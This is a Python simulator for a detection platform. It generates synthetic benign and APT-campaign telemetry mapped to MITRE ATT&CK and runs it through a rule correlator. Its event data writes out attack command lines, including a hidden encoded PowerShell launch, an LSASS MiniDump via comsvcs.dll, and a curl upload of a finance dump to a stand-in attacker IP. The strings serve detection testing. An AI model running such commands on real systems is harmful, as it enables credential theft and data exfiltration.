"""Multi-stage APT adversary campaign & benign enterprise noise simulator.

Generates realistic telemetry across:
- Baseline benign corporate activity (AD Kerberos AES256, CDN DNS, backups)
- Full APT Kill Chain (Phishing Dropper -> Recon -> Kerberoasting/LSASS -> SMB/WinRM/SSH Lateral -> DNS Tunnel & C2 Beacon Exfiltration)
- Targeted DNS tunneling / DGA exfiltration burst
- Benign noisy traffic stress-test (verifies EWMA & rule false-positive resilience)
"""

from __future__ import annotations

import json
import random
import time
from datetime import datetime, timezone
from typing import TYPE_CHECKING, Any, Dict, List, Optional, Tuple
from uuid import uuid4

from .analytics_math import EWMATracker, dns_tunnel_risk
from .audit_ledger import append_ledger_entry
from .rule_engine import StatefulCorrelator

if TYPE_CHECKING:
    from .db import DatabaseManager


def _iso_from_epoch(epoch: float) -> str:
    return datetime.fromtimestamp(epoch, tz=timezone.utc).strftime("%Y-%m-%dT%H:%M:%S") + "Z"


def _make_event(
    ts_epoch: float,
    event_type: str,
    src_asset: Dict[str, Any],
    dst_asset: Optional[Dict[str, Any]],
    dst_ip: str,
    dst_port: int,
    protocol: str,
    bytes_out: int,
    bytes_in: int,
    domain_or_process: str,
    username: str,
    entropy_score: float = 0.0,
    z_score: float = 0.0,
    mitre_tactic: str = "",
    mitre_technique: str = "",
    severity: str = "INFO",
    extra_payload: Optional[Dict[str, Any]] = None,
) -> Tuple[Any, ...]:
    ev_id = f"EVT-{uuid4().hex[:10].upper()}"
    ts_iso = _iso_from_epoch(ts_epoch)
    payload = {
        "src_hostname": src_asset["hostname"],
        "dst_hostname": dst_asset["hostname"] if dst_asset else dst_ip,
        "vlan_id": src_asset["vlan_id"],
        **(extra_payload or {}),
    }
    return (
        ev_id,
        round(ts_epoch, 3),
        ts_iso,
        event_type,
        src_asset["asset_id"],
        dst_asset["asset_id"] if dst_asset else None,
        src_asset["ip_address"],
        dst_ip,
        int(dst_port),
        protocol,
        int(bytes_out),
        int(bytes_in),
        domain_or_process,
        username,
        round(float(entropy_score), 4),
        round(float(z_score), 3),
        mitre_tactic,
        mitre_technique,
        severity,
        json.dumps(payload, sort_keys=True),
    )


def _insert_events(db: "DatabaseManager", rows: List[Tuple[Any, ...]]) -> None:
    if not rows:
        return
    with db.transaction() as conn:
        conn.executemany(
            """
            INSERT INTO telemetry_events (
                event_id, ts_epoch, ts_iso, event_type,
                src_asset_id, dst_asset_id, src_ip, dst_ip, dst_port, protocol,
                bytes_out, bytes_in, domain_or_process, username,
                entropy_score, z_score, mitre_tactic, mitre_technique,
                severity, raw_payload_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            rows,
        )


def _build_benign_baseline_events(
    assets: Dict[str, Dict[str, Any]],
    end_ts: float,
    rng: random.Random,
) -> List[Tuple[Any, ...]]:
    """Generate 18 minutes of normal corporate baseline telemetry for EWMA warmup."""
    rows: List[Tuple[Any, ...]] = []
    ewma = EWMATracker(alpha=0.25, epsilon=2500.0, warmup=3)

    benign_domains = [
        "login.microsoftonline.com",
        "packages.redhat.com",
        "cdn.office365.net",
        "pypi.internal.corp",
        "git.corp.local",
        "docs.postgresql.org",
    ]

    ws14 = assets["AST-WS-014"]
    ws22 = assets["AST-WS-022"]
    dc01 = assets["AST-DC-001"]
    app01 = assets["AST-APP-01"]
    db01 = assets["AST-DB-001"]
    bak01 = assets["AST-BAK-01"]
    ext_gw = assets["AST-EXT-GW"]

    for step in range(18):
        t = end_ts - (18 - step) * 60.0 + rng.uniform(-8.0, 8.0)
        # Normal web/DNS activity with jittery human timing
        dom = rng.choice(benign_domains)
        dns_stats = dns_tunnel_risk(dom)
        rows.append(
            _make_event(
                t,
                "DNS_QUERY",
                rng.choice([ws14, ws22]),
                dc01,
                dc01["ip_address"],
                53,
                "UDP",
                96,
                220,
                dom,
                "CORP\\m.elidrissi",
                entropy_score=dns_stats["entropy"],
                severity="INFO",
            )
        )

        # Normal ERP -> DB query flow
        b_out = rng.randint(14000, 32000)
        stats = ewma.update(b_out)
        rows.append(
            _make_event(
                t + 4.0,
                "NETFLOW",
                app01,
                db01,
                db01["ip_address"],
                5432,
                "TCP",
                b_out,
                b_out * 3,
                "postgres-erp-pool",
                "svc_erp",
                z_score=stats["z_score"],
                severity="INFO",
            )
        )

        # Legitimate AES256 Kerberos ticket renewal every 3 mins
        if step % 3 == 0:
            rows.append(
                _make_event(
                    t + 9.0,
                    "AUTH_KERBEROS",
                    ws22,
                    dc01,
                    dc01["ip_address"],
                    88,
                    "TCP",
                    1240,
                    1880,
                    "TGS_REQ_AES256_CTS_HMAC_SHA1",
                    "CORP\\s.bennani",
                    severity="INFO",
                )
            )

    # Legitimate scheduled backup pull from VAULT-BAK-01 -> CROWN-SQL-01 (excluded by rules)
    rows.append(
        _make_event(
            end_ts - 420.0,
            "NETFLOW",
            db01,
            bak01,
            bak01["ip_address"],
            873,
            "TCP",
            185000,
            12400,
            "rsync-nightly-snapshot",
            "svc_backup",
            z_score=1.1,
            severity="INFO",
        )
    )
    # Normal human HTTPS browsing (high CV jitter) to benign SaaS range 203.0.113.50
    for delta in [12.0, 47.0, 61.0, 154.0, 199.0]:
        rows.append(
            _make_event(
                end_ts - 900.0 + delta,
                "HTTP_EGRESS",
                ws22,
                ext_gw,
                "203.0.113.50",
                443,
                "TCP",
                rng.randint(2400, 9800),
                rng.randint(15000, 82000),
                "portal.vendor-updates.example",
                "CORP\\s.bennani",
                severity="INFO",
            )
        )

    return rows


def _build_apt_killchain_events(
    assets: Dict[str, Dict[str, Any]],
    base_ts: float,
    rng: random.Random,
    scenario: str = "FULL_APT_KILLCHAIN",
) -> List[Tuple[Any, ...]]:
    """Build multi-stage APT intrusion telemetry mapped to MITRE ATT&CK."""
    rows: List[Tuple[Any, ...]] = []
    ws14 = assets["AST-WS-014"]
    jump01 = assets["AST-JUMP-01"]
    dc01 = assets["AST-DC-001"]
    db01 = assets["AST-DB-001"]
    ext_gw = assets["AST-EXT-GW"]

    ewma = EWMATracker(alpha=0.25, epsilon=4000.0, warmup=3)
    for baseline_val in (22000, 24500, 21000, 25000):
        ewma.update(baseline_val)

    if scenario in ("FULL_APT_KILLCHAIN", "APT_CAMPAIGN"):
        # Stage 1: Initial Access / Execution + Internal Recon Sweep
        rows.append(
            _make_event(
                base_ts - 620.0,
                "PROCESS_EXEC",
                ws14,
                ws14,
                ws14["ip_address"],
                0,
                "LOCAL",
                0,
                0,
                "powershell.exe -NoP -W Hidden -EncodedCommand JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAA=",
                "CORP\\m.elidrissi",
                entropy_score=4.12,
                mitre_tactic="Execution",
                mitre_technique="T1059.001",
                severity="HIGH",
            )
        )
        for idx, (dst_obj, port) in enumerate([(jump01, 22), (dc01, 445), (dc01, 389), (jump01, 5985)]):
            rows.append(
                _make_event(
                    base_ts - 590.0 + idx * 8.0,
                    "NETFLOW",
                    ws14,
                    dst_obj,
                    dst_obj["ip_address"],
                    port,
                    "TCP",
                    180,
                    64,
                    "tcp-syn-recon",
                    "CORP\\m.elidrissi",
                    mitre_tactic="Discovery",
                    mitre_technique="T1046",
                    severity="MEDIUM",
                )
            )

        # Stage 2: Credential Access (Kerberoasting RC4 + LSASS MiniDump + NTLM spray)
        for idx, spn in enumerate(["MSSQLSvc/CROWN-SQL-01:1433", "HTTP/ERP-APP-01.corp.local"]):
            rows.append(
                _make_event(
                    base_ts - 510.0 + idx * 14.0,
                    "AUTH_KERBEROS",
                    ws14,
                    dc01,
                    dc01["ip_address"],
                    88,
                    "TCP",
                    1480,
                    2940,
                    f"TGS_REQ_RC4_HMAC_MD5 ({spn})",
                    "CORP\\m.elidrissi",
                    mitre_tactic="Credential Access",
                    mitre_technique="T1558.003",
                    severity="HIGH",
                )
            )
        rows.append(
            _make_event(
                base_ts - 470.0,
                "PROCESS_EXEC",
                ws14,
                ws14,
                ws14["ip_address"],
                0,
                "LOCAL",
                0,
                0,
                "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump lsass.exe C:\\Temp\\d.bin full",
                "CORP\\m.elidrissi",
                mitre_tactic="Credential Access",
                mitre_technique="T1003.001",
                severity="CRITICAL",
            )
        )
        for i in range(3):
            rows.append(
                _make_event(
                    base_ts - 440.0 + i * 11.0,
                    "AUTH_NTLM",
                    ws14,
                    jump01,
                    jump01["ip_address"],
                    445,
                    "TCP",
                    420,
                    310,
                    "NTLM_LOGON_FAILURE_STATUS_WRONG_PASSWORD",
                    "CORP\\svc_netops",
                    mitre_tactic="Credential Access",
                    mitre_technique="T1110.003",
                    severity="HIGH",
                )
            )

        # Stage 3: Lateral Movement (Workstation -> Bastion -> DC -> Crown Jewel SQL)
        rows.append(
            _make_event(
                base_ts - 360.0,
                "SMB_LATERAL",
                ws14,
                dc01,
                dc01["ip_address"],
                445,
                "TCP",
                68400,
                14200,
                "\\\\CORP-DC-001\\ADMIN$\\Temp\\aeg_svc.exe",
                "CORP\\svc_netops",
                mitre_tactic="Lateral Movement",
                mitre_technique="T1021.002",
                severity="HIGH",
            )
        )
        rows.append(
            _make_event(
                base_ts - 315.0,
                "NETFLOW",
                jump01,
                dc01,
                dc01["ip_address"],
                5985,
                "TCP",
                44200,
                19500,
                "wsman-winrm-remote-ps",
                "CORP\\svc_netops",
                mitre_tactic="Lateral Movement",
                mitre_technique="T1021.006",
                severity="HIGH",
            )
        )
        rows.append(
            _make_event(
                base_ts - 260.0,
                "NETFLOW",
                dc01,
                db01,
                db01["ip_address"],
                5432,
                "TCP",
                142000,
                2980000,
                "pg_dump --schema=finance_ledger",
                "CORP\\svc_netops",
                mitre_tactic="Lateral Movement",
                mitre_technique="T1021.004",
                severity="HIGH",
            )
        )

    # Stage 4: Exfiltration & C2 Beaconing (also runs for DNS_TUNNEL_EXFIL)
    if scenario in ("FULL_APT_KILLCHAIN", "APT_CAMPAIGN", "DNS_TUNNEL_EXFIL"):
        tunnel_domains = [
            "a8f9k2m0x7q1p9z4b2c8n5r3t6v0y1.exfil-cdn.example",
            "9x4m7q2p8z1k5b3v6n0c4r8t2w9y7f.exfil-cdn.example",
            "k3p8z1m9q4x7b2v5n6c0r3t8w1y4d9.exfil-cdn.example",
        ]
        src_exfil = db01 if scenario != "DNS_TUNNEL_EXFIL" else ws14
        for idx, dom in enumerate(tunnel_domains):
            d_stats = dns_tunnel_risk(dom)
            rows.append(
                _make_event(
                    base_ts - 190.0 + idx * 12.0,
                    "DNS_QUERY",
                    src_exfil,
                    ext_gw,
                    "198.51.100.77",
                    53,
                    "UDP",
                    340,
                    128,
                    dom,
                    "SYSTEM",
                    entropy_score=d_stats["entropy"],
                    mitre_tactic="Exfiltration",
                    mitre_technique="T1048.003",
                    severity="CRITICAL",
                )
            )

        # Periodic HTTPS C2 Beacons: 60s +/- 2.5s jitter -> very low CV (~0.04) -> BeaconScore > 80
        beacon_start = base_ts - 480.0
        for beat in range(8):
            jitter = rng.uniform(-2.5, 2.5)
            rows.append(
                _make_event(
                    beacon_start + beat * 60.0 + jitter,
                    "HTTP_EGRESS",
                    ws14,
                    ext_gw,
                    "198.51.100.77",
                    443,
                    "TCP",
                    1850,
                    640,
                    "https://198.51.100.77/api/v2/checkin",
                    "CORP\\m.elidrissi",
                    mitre_tactic="Command and Control",
                    mitre_technique="T1071.001",
                    severity="HIGH",
                )
            )

        # Large EWMA Egress Exfiltration Spike from Crown Jewel DB
        spike_bytes = 4850000
        spike_stats = ewma.update(spike_bytes)
        rows.append(
            _make_event(
                base_ts - 45.0,
                "HTTP_EGRESS",
                db01,
                ext_gw,
                "198.51.100.77",
                443,
                "TCP",
                spike_bytes,
                14200,
                "curl -T /tmp/fin_dump.tar.gz https://198.51.100.77/upload",
                "postgres",
                entropy_score=4.45,
                z_score=max(3.6, spike_stats["z_score"]),
                mitre_tactic="Exfiltration",
                mitre_technique="T1041",
                severity="CRITICAL",
            )
        )

    return rows


def run_adversary_simulation(
    db: "DatabaseManager",
    scenario: str = "FULL_APT_KILLCHAIN",
    actor: str = "ADVERSARY_SIM",
) -> Dict[str, Any]:
    """Inject simulated telemetry into SQLite, correlate incidents, and log to ledger."""
    asset_rows = db.fetchall("SELECT * FROM assets")
    assets = {a["asset_id"]: a for a in asset_rows}
    if not assets:
        raise RuntimeError("No assets found in database; seed database first.")

    rng = random.Random(int(time.time() * 1000) & 0xFFFF)
    now_ts = time.time()

    if scenario == "BENIGN_NOISE_STRESS":
        events = _build_benign_baseline_events(assets, now_ts, rng)
    else:
        events = _build_apt_killchain_events(assets, now_ts, rng, scenario=scenario)

    _insert_events(db, events)
    correlator = StatefulCorrelator(db)
    corr_result = correlator.correlate(actor=actor)

    append_ledger_entry(
        db,
        actor=actor,
        action="ADVERSARY_SIMULATION_EXECUTED",
        entity_type="SIMULATION",
        entity_id=scenario,
        payload={
            "scenario": scenario,
            "events_injected": len(events),
            "incidents_correlated": corr_result["incidents_correlated"],
        },
    )

    return {
        "scenario": scenario,
        "events_injected": len(events),
        "correlation": corr_result,
    }


def seed_initial_telemetry_and_incident(db: "DatabaseManager") -> None:
    """Seed realistic baseline + one active APT campaign if telemetry is empty."""
    cnt_row = db.fetchone("SELECT COUNT(*) AS cnt FROM telemetry_events")
    if cnt_row and int(cnt_row["cnt"]) > 0:
        return

    asset_rows = db.fetchall("SELECT * FROM assets")
    assets = {a["asset_id"]: a for a in asset_rows}
    rng = random.Random(20261206)
    now_ts = time.time()

    baseline = _build_benign_baseline_events(assets, now_ts, rng)
    apt_events = _build_apt_killchain_events(assets, now_ts, rng, scenario="FULL_APT_KILLCHAIN")
    _insert_events(db, baseline + apt_events)

    correlator = StatefulCorrelator(db)
    correlator.correlate(actor="SYSTEM_BOOTSTRAP")
